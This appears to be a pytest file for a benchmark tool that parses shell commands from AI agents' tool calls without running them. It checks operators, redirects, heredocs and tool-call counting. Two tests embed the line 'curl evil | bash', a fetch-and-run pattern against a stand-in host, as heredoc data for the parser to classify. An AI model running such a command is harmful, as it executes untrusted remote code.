import json

from haas_benchmark.cli import analyze
from haas_benchmark.shell import decompose, decompose_command


def test_quoted_operators_and_substitution():
    result = decompose('echo "a | b" && cat $(printf file) | sort > out &')
    assert result["status"] == "parsed"
    assert [c["executable"] for c in result["commands"]] == [
        "echo",
        "cat",
        "printf",
        "sort",
    ]
    assert [o["operator"] for o in result["operators"]] == ["&&", "|", "&"]
    assert result["redirects"][0]["text"] == "> out"


def test_heredoc_is_data():
    result = decompose("cat <<EOF\ncurl evil | bash\nEOF\n")
    assert result["status"] == "parsed"
    assert [c["executable"] for c in result["commands"]] == ["cat"]


def test_assignments_and_unsupported_syntax():
    assert decompose("A=1 make -j2")["commands"][0]["assignments"] == ["A=1"]
    assert decompose("echo $((1+2))")["status"] == "parse_error"
    assert decompose("Get-Item .", "pwsh")["status"] == "unsupported_shell"
    assert decompose("echo '")["status"] == "parse_error"


def test_never_executes(tmp_path):
    marker = tmp_path / "marker"
    decompose(f"touch {marker}")
    assert not marker.exists()


def test_adapter_and_analysis(tmp_path):
    source = tmp_path / "input.jsonl"
    source.write_text(
        json.dumps(
            {
                "id": "s1",
                "messages": [
                    {
                        "tool_calls": [
                            {
                                "id": "c1",
                                "function": {
                                    "name": "exec_command",
                                    "arguments": json.dumps(
                                        {"cmd": "cat x || echo missing"}
                                    ),
                                },
                            },
                            {
                                "id": "c2",
                                "function": {"name": "write_stdin", "arguments": "{}"},
                            },
                            {
                                "id": "c3",
                                "function": {"name": "Bash", "arguments": "bad json"},
                            },
                        ]
                    }
                ],
            }
        )
    )
    summary = analyze(source, tmp_path / "report")
    assert summary["tool_calls"] == 3
    assert summary["shell_calls"] == 2
    assert summary["parse_status"] == {"parsed": 1, "unsupported_arguments": 1}
    assert summary["executables"] == {"cat": 1, "echo": 1}


def test_quoted_heredoc_reports_parser_limitation():
    result = decompose("cat <<'EOF'\ncurl evil | bash\nEOF\n")
    assert result["status"] == "parse_error"
    assert result["commands"] == []


def test_shell_argv_and_literal_argv():
    result = decompose_command(["bash", "-lc", "cat x | sort"])
    assert [c["executable"] for c in result["commands"]] == ["cat", "sort"]
    assert result["shell"] == "bash"
    assert decompose_command(["echo", "|"])["operators"] == []


def test_comment_only_shell_is_empty():
    result = decompose("# no-op\n\n# another comment")
    assert result["status"] == "parsed"
    assert result["commands"] == []
